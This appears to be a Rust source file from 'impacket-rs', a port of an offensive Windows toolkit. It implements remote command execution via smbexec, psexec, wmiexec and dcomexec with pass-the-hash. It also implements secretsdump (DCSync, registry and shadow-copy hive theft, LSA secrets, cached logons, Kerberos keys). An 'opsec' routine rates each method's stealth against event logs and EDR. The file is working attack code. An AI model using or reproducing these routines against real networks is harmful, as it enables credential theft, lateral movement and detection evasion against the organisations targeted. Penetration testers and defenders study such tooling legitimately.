        println!("[*] Resolved {} principals.", resolved);
        Ok(())
    })();
    if let Err(e) = result {
        eprintln!("[-] lookupsid error: {}", e);
        std::process::exit(1);
    }
}

/// Extracts the first positional arg after the target that is not part of a known `-flag value` pair.
fn positional_after_target(args: &[String]) -> Option<String> {
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-hashes" | "--compat" | "-compat" | "-port" => i += 2,
            _ => return Some(args[i].clone()),
        }
    }
    None
}

/// Extracts all positional args after the target, skipping `-flag value` pairs.
fn positionals_after_target(args: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-hashes" | "--compat" | "-compat" | "-port" => i += 2,
            _ => {
                out.push(args[i].clone());
                i += 1;
            }
        }
    }
    out
}

fn format_size(bytes: u64) -> String {
    const KB: u64 = 1024;
    const MB: u64 = 1024 * KB;
    const GB: u64 = 1024 * MB;
    if bytes >= GB {
        format!("{:.1} GB", bytes as f64 / GB as f64)
    } else if bytes >= MB {
        format!("{:.1} MB", bytes as f64 / MB as f64)
    } else if bytes >= KB {
        format!("{:.1} KB", bytes as f64 / KB as f64)
    } else {
        format!("{} B", bytes)
    }
}

fn format_filetime(ft: FileTime) -> String {
    match ft.to_unix_secs() {
        Some(secs) if secs > 0 => {
            let days = (secs / 86400) as i64;
            let time_in_day = secs % 86400;
            let hours = time_in_day / 3600;
            let mins = (time_in_day % 3600) / 60;
            let s = time_in_day % 60;
            let z = days + 719468;
            let era = (if z >= 0 { z } else { z - 146096 }) / 146097;
            let doe = (z - era * 146097) as u32;
            let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
            let y = yoe as i64 + era * 400;
            let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
            let mp = (5 * doy + 2) / 153;
            let d = doy - (153 * mp + 2) / 5 + 1;
            let m = if mp < 10 { mp + 3 } else { mp - 9 };
            let year = if m <= 2 { y + 1 } else { y };
            format!("{:04}-{:02}-{:02} {:02}:{:02}:{:02}", year, m, d, hours, mins, s)
        }
        _ => "N/A".to_string(),
    }
}

fn display_directory_listing(entries: &[impacket_smb::SmbDirectoryEntry]) {
    println!("{:<6} {:>10}  {:<19}  Name", "Type", "Size", "Last Modified");
    println!("{:-<6} {:-<10}  {:-<19}  {:-<20}", "", "", "", "");
    for e in entries {
        let type_str = if e.is_directory { "<DIR>" } else { "FILE" };
        let size_str = if e.is_directory { String::new() } else { format_size(e.end_of_file) };
        let date_str = format_filetime(e.last_write_time);
        println!("{:<6} {:>10}  {:<19}  {}", type_str, size_str, date_str, e.name);
    }
    println!("[*] {} entries.", entries.len());
}

fn cmd_smbexec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.iter().any(|a| a == "--opsec" || a == "-opsec") {
        print_opsec_profile("smbexec");
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let command = match positional_after_target(args) {
        Some(c) => c,
        None => {
            eprintln!("[-] smbexec needs a command: smbexec <TARGET> \"<command>\" [-hashes :NT]");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    match impacket_msrpc::exec::smbexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &command,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            print!("{}", output);
            if !output.ends_with('\n') {
                println!();
            }
        }
        Err(e) => {
            eprintln!("[-] smbexec error: {}", e);
            std::process::exit(1);
        }
    }
}

pub fn print_opsec_profile(tool: &str) {
    println!("[*] OPSEC Telemetry Risk Profile for '{}':", tool);
    match tool.to_lowercase().as_str() {
        "psexec" => {
            println!("  [!] Risk Level     : CRITICAL / HIGH (Loudest Execution Method)");
            println!("  [!] Event Log IDs  : EID 7045 (New Service Created), EID 4697 (Service Installed), EID 5145 (Network Share Accessed), EID 4688 (Process Creation)");
            println!("  [!] Disk Artifacts : Service executable uploaded to ADMIN$ or C$\\Windows");
            println!("  [!] Registry Keys  : HKLM\\SYSTEM\\CurrentControlSet\\Services\\<service_name>");
            println!("  [!] EDR Triggers   : High-confidence alert on executable write to ADMIN$ followed by immediate Service creation");
        }
        "smbexec" => {
            println!("  [!] Risk Level     : HIGH (Loud Service Creation)");
            println!("  [!] Event Log IDs  : EID 7045 (Temporary Service Created), EID 4688 (cmd.exe %COMSPEC% child of services.exe), EID 5145 (ADMIN$ access)");
            println!("  [!] Disk Artifacts : Temporary batch file / redirect output file on ADMIN$");
            println!("  [!] EDR Triggers   : services.exe -> cmd.exe process parent anomaly flag");
        }
        "atexec" => {
            println!("  [!] Risk Level     : MEDIUM (Task Scheduler API)");
            println!("  [!] Event Log IDs  : EID 4698 (Task Created), EID 4699 (Task Deleted), EID 4702 (Task Updated), EID 4688 (Task Process Creation)");
            println!("  [!] Disk Artifacts : Task XML in C:\\Windows\\System32\\Tasks\\, redirect file on ADMIN$");
            println!("  [!] EDR Triggers   : Short-lived scheduled task creation and immediate deletion");
        }
        "wmiexec" => {
            println!("  [!] Risk Level     : LOW-MEDIUM (WMI Execution)");
            println!("  [!] Event Log IDs  : EID 4688 (Process Creation parented by wmiprvse.exe), EID 5861 (WMI Activity), EID 5145 (Share Object Accessed)");
            println!("  [!] Disk Artifacts : Zero service binaries. Temporary output file on ADMIN$");
            println!("  [!] EDR Triggers   : wmiprvse.exe -> cmd.exe process tree anomaly (monitored by Sysmon/CrowdStrike/Defender)");
        }
        "dcomexec" => {
            println!("  [!] Risk Level     : VERY LOW (High Stealth)");
            println!("  [!] Event Log IDs  : EID 4688 (Process Creation parented by explorer.exe), EID 5145 (Share Object Accessed)");
            println!("  [!] Disk Artifacts : Zero service creation, zero scheduled task");
            println!("  [!] EDR Triggers   : Explorer.exe parent looks like interactive user execution, masking the lateral movement");
        }
        "winrm" => {
            println!("  [!] Risk Level     : VERY LOW (Legitimate Administrative Protocol)");
            println!("  [!] Event Log IDs  : EID 4688 (Process Creation parented by wsmprovhost.exe), EID 91/6 (WinRM Activity)");
            println!("  [!] Disk Artifacts : Zero disk artifacts. Output streamed in-memory via SOAP XML");
            println!("  [!] EDR Triggers   : Appears as standard sysadmin management activity");
        }
        _ => {
            println!("  [*] Generic Tool   : Standard MSRPC / SMB network telemetry");
            println!("  [*] Event Log IDs  : EID 4624 (Logon Type 3 - Network), EID 5140/5145 (Share Access)");
        }
    }
    println!();
}

fn cmd_opsec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs opsec <TOOL_NAME|all>");
        println!("       Predicts Windows Event Log IDs, disk artifacts, and EDR tripwires for lateral movement tools.");
        println!();
        println!("Supported tools: psexec, smbexec, atexec, wmiexec, dcomexec, winrm, all");
        return;
    }
    let target = args[0].to_lowercase();
    if target == "all" {
        for t in &["psexec", "smbexec", "atexec", "wmiexec", "dcomexec", "winrm"] {
            print_opsec_profile(t);
        }
    } else {
        print_opsec_profile(&target);
    }
}

fn cmd_psexec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.iter().any(|a| a == "--opsec" || a == "-opsec") {
        print_opsec_profile("psexec");
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let command = match positional_after_target(args) {
        Some(c) => c,
        None => {
            eprintln!("[-] psexec needs a command: psexec <TARGET> \"<command>\" [-share ADMIN$] [-hashes :NT]");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut custom_share: Option<&str> = None;
    let mut i = 0;
    while i < args.len() {
        if args[i] == "-share" && i + 1 < args.len() {
            custom_share = Some(&args[i + 1]);
            i += 2;
        } else {
            i += 1;
        }
    }

    match impacket_msrpc::psexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &command,
        custom_share,
        None,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            print!("{}", output);
            if !output.ends_with('\n') {
                println!();
            }
        }
        Err(e) => {
            eprintln!("[-] psexec error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_wmiexec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.iter().any(|a| a == "--opsec" || a == "-opsec") {
        print_opsec_profile("wmiexec");
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let command = match positional_after_target(args) {
        Some(c) => c,
        None => {
            eprintln!("[-] wmiexec needs a command: wmiexec <TARGET> \"<command>\" [-share ADMIN$] [-hashes :NT]");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut custom_share: Option<&str> = None;
    let mut i = 0;
    while i < args.len() {
        if args[i] == "-share" && i + 1 < args.len() {
            custom_share = Some(&args[i + 1]);
            i += 2;
        } else {
            i += 1;
        }
    }

    match impacket_msrpc::wmiexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &command,
        custom_share,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            print!("{}", output);
            if !output.ends_with('\n') {
                println!();
            }
        }
        Err(e) => {
            eprintln!("[-] wmiexec error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_cap_audit(args: &[String]) {
    print!("{}", version::BANNER);
    let Some(path) = args.first() else {
        eprintln!("Usage: impacket-rs cap-audit <conditional_access_policies.json>");
        std::process::exit(1);
    };
    let Ok(raw) = std::fs::read_to_string(path) else {
        eprintln!("[-] Failed to read '{}'", path);
        std::process::exit(1);
    };
    let mut total = 0usize;
    let mut bypassable = 0usize;
    for line in raw.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || !trimmed.contains("displayName") {
            continue;
        }
        total += 1;
        let state = if trimmed.contains("enabledForReportingButNotEnforced") {
            "reportOnly"
        } else if trimmed.contains("\"disabled\"") {
            "disabled"
        } else {
            "enabled"
        };
        let policy = impacket_ldap::bloodhound::ConditionalAccessPolicy {
            display_name: trimmed.to_string(),
            state: state.to_string(),
            requires_mfa: trimmed.contains("\"mfa\""),
            requires_compliant_device: trimmed.contains("compliantDevice"),
        };
        if impacket_ldap::bloodhound::is_cap_bypassable(&policy) {
            bypassable += 1;
            println!("[!] Bypassable/Weak CAP (state={}): {}", policy.state, policy.display_name);
        }
    }
    println!("[*] Audited {} policies; {} bypassable/weak.", total, bypassable);
}

fn cmd_dcomexec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.iter().any(|a| a == "--opsec" || a == "-opsec") {
        print_opsec_profile("dcomexec");
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let command = match positional_after_target(args) {
        Some(c) => c,
        None => {
            eprintln!("[-] dcomexec needs a command: dcomexec <TARGET> \"<command>\" [-object mmc20|shellwindows|shellbrowserwindow] [-share ADMIN$]");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut custom_share: Option<&str> = None;
    let mut object = impacket_msrpc::DcomObject::Mmc20;
    let mut i = 0;
    while i < args.len() {
        if args[i] == "-share" && i + 1 < args.len() {
            custom_share = Some(&args[i + 1]);
            i += 2;
        } else if args[i] == "-object" && i + 1 < args.len() {
            let obj_str = args[i + 1].to_lowercase();
            if obj_str.contains("shellwindows") {
                object = impacket_msrpc::DcomObject::ShellWindows;
            } else if obj_str.contains("shellbrowser") {
                object = impacket_msrpc::DcomObject::ShellBrowserWindow;
            } else {
                object = impacket_msrpc::DcomObject::Mmc20;
            }
            i += 2;
        } else {
            i += 1;
        }
    }

    match impacket_msrpc::dcomexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &command,
        object,
        custom_share,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            print!("{}", output);
            if !output.ends_with('\n') {
                println!();
            }
        }
        Err(e) => {
            eprintln!("[-] dcomexec error: {}", e);
            std::process::exit(1);
        }
    }
}

fn rand_hex() -> String {
    let n = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0xC0FFEE);
    format!("{:08x}", (n as u64) ^ (n >> 64) as u64)
}

/// Remote secretsdump: Active Directory DCSync via MS-DRSR or SAM+SYSTEM+SECURITY hives via MS-RRP.
fn cmd_secretsdump(args: &[String]) {
    use impacket_core::CoreError;
    use impacket_msrpc::drsr::{self, ds_name_format, kerb_etype};
    use impacket_msrpc::rrp::{RrpClient, MAXIMUM_ALLOWED};

    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();

    // Parse DCSync and hive extraction command-line flags
    let mut just_dc = false;
    let mut just_dc_user: Option<String> = None;
    let mut just_dc_ntlm = false;
    let mut dump_security = false;
    let mut use_vss = false;
    let mut use_reg = false;
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-just-dc" | "--just-dc" => just_dc = true,
            "-just-dc-ntlm" | "--just-dc-ntlm" => {
                just_dc = true;
                just_dc_ntlm = true;
            }
            "-just-dc-user" | "--just-dc-user" => {
                just_dc = true;
                if i + 1 < args.len() {
                    just_dc_user = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-security" | "--security" => dump_security = true,
            "-use-vss" | "--use-vss" | "-vss" | "--vss" => use_vss = true,
            "-use-reg" | "--use-reg" | "-reg" | "--reg" | "-stealth" | "--stealth" => use_reg = true,
            _ => {}
        }
        i += 1;
    }

    // -------------------------------------------------------------------------
    // Mode A: Active Directory DCSync (MS-DRSR / DRSUAPI)
    // -------------------------------------------------------------------------
    if just_dc {
        println!("[*] Connecting to Active Directory DRSUAPI on {}", host);
        let run_drs = (|| -> Result<(), CoreError> {
            let transport = match SmbPipeTransport::connect(
                host,
                &spec.domain,
                &spec.username,
                &cred,
                "lsass",
                drsr::DRSUAPI_INTERFACE_UUID,
                drsr::DRSUAPI_VERSION_MAJOR,
                drsr::DRSUAPI_VERSION_MINOR,
                spec.compat_profile,
                DEFAULT_TIMEOUT,
            ) {
                Ok(t) => t,
                Err(_) => SmbPipeTransport::connect(
                    host,
                    &spec.domain,
                    &spec.username,
                    &cred,
                    "drsuapi",
                    drsr::DRSUAPI_INTERFACE_UUID,
                    drsr::DRSUAPI_VERSION_MAJOR,
                    drsr::DRSUAPI_VERSION_MINOR,
                    spec.compat_profile,
                    DEFAULT_TIMEOUT,
                )?,
            };

            let session_key = transport.session_key().to_vec();
            let mut drs = impacket_msrpc::DrsClient::new(transport, &session_key);
            println!("[*] Binding to DRSUAPI and negotiating RPC extensions...");
            let _handle = drs.bind()?;

            if let Some(user_name) = just_dc_user {
                println!("[*] Resolving user '{}' via DRSCrackNames...", user_name);
                let cracked = drs
                    .crack_name(
                        &user_name,
                        ds_name_format::DS_NT4_ACCOUNT_NAME_SANS_DOMAIN,
                        ds_name_format::DS_UNIQUE_ID_NAME,
                    )
                    .unwrap_or_else(|_| user_name.clone());

                let mut guid = [0u8; 16];
                if let Ok(u) = impacket_ndr::RpcUuid::parse(cracked.trim_matches('{').trim_matches('}')) {
                    guid = u.to_le_bytes();
                }

                println!("[*] Replicating credentials via DRSGetNCChanges...");
                let account = drs.sync_user_guid(&guid)?;
                println!();
                println!("[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)");
                println!("{}", account.to_secretsdump_line());

                if !just_dc_ntlm {
                    if !account.kerberos_keys.is_empty() {
                        println!();
                        println!("[*] Kerberos keys grabbed:");
                        for (etype, k) in &account.kerberos_keys {
                            let mut hex_k = String::with_capacity(k.len() * 2);
                            for b in k {
                                hex_k.push_str(&format!("{:02x}", b));
                            }
                            println!("{}:{}:{}", account.account_name, kerb_etype::etype_name(*etype), hex_k);
                        }
                    }
                    if let Some(ref clear) = account.cleartext_password {
                        println!();
                        println!("[*] ClearText password grabbed:");
                        println!("{}:CLEARTEXT:{}", account.account_name, clear);
                    }
                }
            } else {
                println!("[*] Enumerating domain accounts via MS-SAMR for full DCSync...");
                let samr_iface = &WELL_KNOWN_INTERFACES[IFACE_SAMR];
                let samr_transport = SmbPipeTransport::connect(
                    host,
                    &spec.domain,
                    &spec.username,
                    &cred,
                    "samr",
                    samr_iface.uuid,
                    samr_iface.version_major,
                    samr_iface.version_minor,
                    spec.compat_profile,
                    DEFAULT_TIMEOUT,
                )?;
                let mut samr = impacket_msrpc::SamrClient::new(samr_transport);
                let server_name = format!(r"\\{}", host);
                let server = samr.connect5(&server_name, 0x0000_0230)?;
                let domains = samr.enumerate_domains(&server)?;
                for d in &domains {
                    if d.name.eq_ignore_ascii_case("Builtin") {
                        continue;
                    }
                    let sid = samr.lookup_domain(&server, &d.name)?;
                    let dom = samr.open_domain(&server, 0x0000_0300, &sid)?;
                    let users = samr.enumerate_users(&dom, 0)?;
                    println!("[*] Replicating {} domain accounts in '{}'...", users.len(), d.name);
                    for u in &users {
                        let mut guid = [0u8; 16];
                        guid[0..4].copy_from_slice(&u.relative_id.to_le_bytes());
                        if let Ok(acc) = drs.sync_user_guid(&guid) {
                            println!("{}", acc.to_secretsdump_line());
                            if !just_dc_ntlm {
                                for (etype, k) in &acc.kerberos_keys {
                                    let mut hex_k = String::with_capacity(k.len() * 2);
                                    for b in k {
                                        hex_k.push_str(&format!("{:02x}", b));
                                    }
                                    println!("{}:{}:{}", acc.account_name, kerb_etype::etype_name(*etype), hex_k);
                                }
                                if let Some(ref clear) = acc.cleartext_password {
                                    println!("{}:CLEARTEXT:{}", acc.account_name, clear);
                                }
                            }
                        }
                    }
                }
            }

            let _ = drs.unbind();
            Ok(())
        })();

        if let Err(e) = run_drs {
            eprintln!("[-] DCSync error: {}", e);
            std::process::exit(1);
        }
        return;
    }

    // -------------------------------------------------------------------------
    // Mode B: Remote Registry (MS-RRP) Direct In-Memory Extraction (regsecrets)
    // -------------------------------------------------------------------------
    if use_reg {
        println!("[*] Extracting secrets directly via MS-RRP (zero remote disk writes)...");
        let rrp_iface = &WELL_KNOWN_INTERFACES[IFACE_RRP];
        let run_reg = (|| -> Result<(), CoreError> {
            let transport = SmbPipeTransport::connect(
                host, &spec.domain, &spec.username, &cred, "winreg",
                rrp_iface.uuid, rrp_iface.version_major, rrp_iface.version_minor,
                spec.compat_profile, DEFAULT_TIMEOUT,
            )?;
            let mut rrp = RrpClient::new(transport);
            let report = impacket_sam::regsecrets_dump(&mut rrp)?;

            println!("[*] BootKey: {}", impacket_core::encode_hex(&report.bootkey));
            println!();
            println!("[*] Dumping SAM hashes (uid:rid:lmhash:nthash)");
            for a in &report.sam_accounts {
                println!("{}", a.to_secretsdump_line());
            }
            println!("[*] {} accounts.", report.sam_accounts.len());

            if dump_security {
                if !report.cached_logons.is_empty() {
                    println!();
                    println!("[*] Dumping cached domain logon information (domain/username:hash)");
                    for c in &report.cached_logons {
                        println!("{}", c.format_hashcat());
                    }
                    println!("[*] {} cached credentials.", report.cached_logons.len());
                }
                if !report.lsa_secrets.is_empty() {
                    println!();
                    println!("[*] Dumping LSA Secrets");
                    for s in &report.lsa_secrets {
                        if let Some(ref text) = s.secret_text {
                            println!("{}:{}", s.name, text);
                        } else {
                            println!("{}:(hex){}", s.name, impacket_core::encode_hex(&s.secret_raw));
                        }
                    }
                    println!("[*] {} LSA secrets.", report.lsa_secrets.len());
                }
            }
            Ok(())
        })();
        if let Err(e) = run_reg {
            eprintln!("[-] regsecrets error: {}", e);
            std::process::exit(1);
        }
        return;
    }

    // -------------------------------------------------------------------------
    // Mode C: Volume Shadow Copy (VSS via WMI) Hive Extraction
    // -------------------------------------------------------------------------
    if use_vss {
        println!("[*] Creating Volume Shadow Copy via WMI (agentless shadow dump)...");
        let run_vss = (|| -> Result<(), CoreError> {
            let create_cmd = impacket_sam::shadowcopy::build_shadow_create_command_wmic(r"C:\");
            let _ = impacket_msrpc::wmiexec(
                host, &spec.domain, &spec.username, &cred, &create_cmd,
                Some("ADMIN$"), spec.compat_profile, DEFAULT_TIMEOUT,
            );
            let list_cmd = impacket_sam::shadowcopy::build_shadow_list_command();
            let list_output = impacket_msrpc::wmiexec(
                host, &spec.domain, &spec.username, &cred, &list_cmd,
                Some("ADMIN$"), spec.compat_profile, DEFAULT_TIMEOUT,
            ).unwrap_or_default();

            let shadow_info = impacket_sam::shadowcopy::parse_shadow_list_output(&list_output)?;
            println!("[*] Created shadow copy: {}", shadow_info.shadow_id);
            println!("[*] Shadow device: {}", shadow_info.device_path);

            let token = rand_hex();
            let hives = impacket_sam::shadowcopy::hive_names(dump_security);
            for h in &hives {
                let copy_cmd = impacket_sam::shadowcopy::build_hive_copy_command(
                    &shadow_info.device_path, h, &token,
                );
                let _ = impacket_msrpc::wmiexec(
                    host, &spec.domain, &spec.username, &cred, &copy_cmd,
                    Some("ADMIN$"), spec.compat_profile, DEFAULT_TIMEOUT,
                );
            }

            // Download copied hives via SMB
            let mut conn = impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT)?;
            conn.login(&spec.domain, &spec.username, &cred, "impacket-rs")?;
            conn.tree_connect_share(host, "C$")?;

            let system = conn.read_full_file(&format!(r"Windows\Temp\SYSTEM_{}.hive", token))?;
            let sam = conn.read_full_file(&format!(r"Windows\Temp\SAM_{}.hive", token))?;
            let security = if dump_security {
                conn.read_full_file(&format!(r"Windows\Temp\SECURITY_{}.hive", token)).ok()
            } else {
                None
            };

            // Cleanup temp hive files
            for h in &hives {
                let _ = conn.delete_file(&format!(r"Windows\Temp\{}_{}.hive", h, token));
            }

            // Delete shadow copy
            let del_cmd = impacket_sam::shadowcopy::build_shadow_delete_command(&shadow_info.shadow_id);
            let _ = impacket_msrpc::wmiexec(
                host, &spec.domain, &spec.username, &cred, &del_cmd,
                Some("ADMIN$"), spec.compat_profile, DEFAULT_TIMEOUT,
            );

            // Parse downloaded hives
            let accounts = impacket_sam::secretsdump_local(&sam, &system)?;
            println!("[*] Dumping SAM hashes (uid:rid:lmhash:nthash)");
            for a in &accounts {
                println!("{}", a.to_secretsdump_line());
            }
            println!("[*] {} accounts.", accounts.len());

            if let Some(sec_bytes) = security {
                let bootkey = impacket_sam::bootkey_from_system_hive(&system)?;
                let lsa = impacket_sam::LsaParser::new(&sec_bytes, bootkey)?;
                println!();
                println!("[*] Dumping cached domain logon information");
                if let Ok(cached) = lsa.dump_cached_hashes() {
                    for c in &cached {
                        println!("{}", c.format_hashcat());
                    }
                }
                println!();
                println!("[*] Dumping LSA Secrets");
                if let Ok(secrets) = lsa.dump_secrets() {
                    for s in &secrets {
                        if let Some(ref text) = s.secret_text {
                            println!("{}:{}", s.name, text);
                        } else {
                            println!("{}:(hex){}", s.name, impacket_core::encode_hex(&s.secret_raw));
                        }
                    }
                }
            }
            Ok(())
        })();
        if let Err(e) = run_vss {
            eprintln!("[-] VSS secretsdump error: {}", e);
            std::process::exit(1);
        }
        return;
    }

    // -------------------------------------------------------------------------
    // Mode D: Remote Registry (MS-RRP) Hive Extraction
    // -------------------------------------------------------------------------
    let token = rand_hex();
    let hives_to_dump = if dump_security {
        vec!["SYSTEM", "SAM", "SECURITY"]
    } else {
        vec!["SYSTEM", "SAM"]
    };

    let result = (|| -> Result<Vec<u8>, CoreError> {
        let rrp_iface = &WELL_KNOWN_INTERFACES[IFACE_RRP];
        let transport = SmbPipeTransport::connect(
            host, &spec.domain, &spec.username, &cred, "winreg",
            rrp_iface.uuid, rrp_iface.version_major, rrp_iface.version_minor,
            spec.compat_profile, DEFAULT_TIMEOUT,
        )?;
        let mut rrp = RrpClient::new(transport);
        let hklm = rrp.open_local_machine(MAXIMUM_ALLOWED)?;
        for hive in &hives_to_dump {
            let key = rrp.open_key(&hklm, hive, MAXIMUM_ALLOWED)?;
            rrp.save_key(&key, &format!(r"..\Temp\{}_{}.save", hive, token))?;
            let _ = rrp.close_key(&key);
        }
        let _ = rrp.close_key(&hklm);
        Ok(hklm.to_vec())
    })();
    if let Err(e) = result {
        eprintln!("[-] secretsdump (RRP save) error: {}", e);
        std::process::exit(1);
    }

    // Download saved hives from C$\Windows\Temp and clean up
    type SavedHives = (Vec<u8>, Vec<u8>, Option<Vec<u8>>);
    let download = (|| -> Result<SavedHives, CoreError> {
        let mut conn = impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT)?;
        conn.login(&spec.domain, &spec.username, &cred, "impacket-rs")?;
        conn.tree_connect_share(host, "C$")?;
        let system = conn.read_full_file(&format!(r"Windows\Temp\SYSTEM_{}.save", token))?;
        let sam = conn.read_full_file(&format!(r"Windows\Temp\SAM_{}.save", token))?;
        let _ = conn.delete_file(&format!(r"Windows\Temp\SYSTEM_{}.save", token));
        let _ = conn.delete_file(&format!(r"Windows\Temp\SAM_{}.save", token));
        let security = if dump_security {
            let sec = conn.read_full_file(&format!(r"Windows\Temp\SECURITY_{}.save", token))?;
            let _ = conn.delete_file(&format!(r"Windows\Temp\SECURITY_{}.save", token));
            Some(sec)
        } else {
            None
        };
        Ok((sam, system, security))
    })();

    let (sam, system, security) = match download {
        Ok(trio) => trio,
        Err(e) => {
            eprintln!("[-] secretsdump (download) error: {}", e);
            std::process::exit(1);
        }
    };

    match impacket_sam::secretsdump_local(&sam, &system) {
        Ok(accounts) => {
            println!("[*] Dumping SAM hashes (uid:rid:lmhash:nthash)");
            for a in &accounts {
                println!("{}", a.to_secretsdump_line());
            }
            println!("[*] {} accounts.", accounts.len());
        }
        Err(e) => {
            eprintln!("[-] secretsdump (parse) error: {}", e);
            std::process::exit(1);
        }
    }

    if let Some(sec_bytes) = security {
        let bootkey = match impacket_sam::bootkey_from_system_hive(&system) {
            Ok(k) => k,
            Err(e) => {
                eprintln!("[-] cannot extract BootKey from SYSTEM hive: {}", e);
                return;
            }
        };

        let lsa_parser = match impacket_sam::LsaParser::new(&sec_bytes, bootkey) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("[-] failed to initialize LSA parser: {}", e);
                return;
            }
        };

        println!();
        println!("[*] Dumping cached domain logon information (domain/username:hash)");
        if let Ok(cached_list) = lsa_parser.dump_cached_hashes() {
            for c in &cached_list {
                println!("{}", c.format_hashcat());
            }
            println!("[*] {} cached credentials.", cached_list.len());
        }

        println!();
        println!("[*] Dumping LSA Secrets");
        if let Ok(secrets) = lsa_parser.dump_secrets() {
            for s in &secrets {
                println!("[*] {}", s.name);
                if let Some(ref txt) = s.secret_text {
                    println!("    {}", txt);
                }
            }
            println!("[*] {} LSA secrets.", secrets.len());
        }
    }
}

fn cmd_secretsdump_local(args: &[String]) {
    print!("{}", version::BANNER);
    if args.len() < 2 {
        eprintln!("[-] usage: secretsdump-local <SAM_HIVE_FILE> <SYSTEM_HIVE_FILE> [SECURITY_HIVE_FILE]");
        std::process::exit(1);
    }
    let sam = match std::fs::read(&args[0]) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] cannot read SAM hive '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };
    let system = match std::fs::read(&args[1]) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] cannot read SYSTEM hive '{}': {}", args[1], e);
            std::process::exit(1);
        }
    };
    match impacket_sam::secretsdump_local(&sam, &system) {
        Ok(accounts) => {
            println!("[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)");
            for a in &accounts {
                println!("{}", a.to_secretsdump_line());
            }
            println!("[*] {} accounts.", accounts.len());
        }
        Err(e) => {
            eprintln!("[-] secretsdump-local error: {}", e);
            std::process::exit(1);
        }
    }

    if args.len() >= 3 {
        let sec_path = &args[2];
        let security = match std::fs::read(sec_path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] cannot read SECURITY hive '{}': {}", sec_path, e);
                return;
            }
        };

        let bootkey = match impacket_sam::bootkey_from_system_hive(&system) {
            Ok(k) => k,
            Err(e) => {
                eprintln!("[-] cannot extract BootKey from SYSTEM hive: {}", e);
                return;
            }
        };

        let lsa_parser = match impacket_sam::LsaParser::new(&security, bootkey) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("[-] failed to initialize LSA parser: {}", e);
                return;
            }
        };

        println!();
        println!("[*] Dumping cached domain logon information (domain/username:hash)");
        match lsa_parser.dump_cached_hashes() {
            Ok(cached_list) => {
                for c in &cached_list {
                    println!("{}", c.format_hashcat());
                }
                println!("[*] {} cached credentials.", cached_list.len());
            }
            Err(e) => {
                eprintln!("[-] error dumping cached hashes: {}", e);
            }
        }

        println!();
        println!("[*] Dumping LSA Secrets");
        match lsa_parser.dump_secrets() {
            Ok(secrets) => {
                for s in &secrets {
                    println!("[*] {}", s.name);
                    if let Some(ref txt) = s.secret_text {
                        println!("    {}", txt);
                    } else {
                        println!("    (hex): {}", encode_hex(&s.secret_raw));
                    }
                }
                println!("[*] {} LSA secrets.", secrets.len());
            }
            Err(e) => {
                eprintln!("[-] error dumping LSA secrets: {}", e);
            }
        }
    }
}

